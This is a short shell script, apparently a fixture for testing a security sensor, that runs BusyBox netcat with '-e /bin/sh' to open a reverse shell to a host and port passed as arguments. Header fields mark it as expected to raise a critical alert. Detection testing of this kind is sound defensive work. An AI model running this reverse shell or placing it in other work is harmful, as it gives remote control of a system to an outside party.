#!/bin/sh
# @file busybox-nc-e.sh
# @brief The netcat of BusyBox connects and becomes the shell of the system on the connection.
# @author Santiago Caicedo
#
# source: revshells.com, BusyBox nc -e
# mode: reverse-tcp
# needs: busybox
# expect: alert
# rule: R1
# severity: critical

# The shell is given by its path. Given as a bare name, a BusyBox built to prefer the programs it carries
# executes itself again through /proc/self/exe instead, and what the sensor says then depends on how BusyBox
# was built. proc-self-exe measures that case with a shell that every system has.
exec busybox nc "$1" "$2" -e /bin/sh
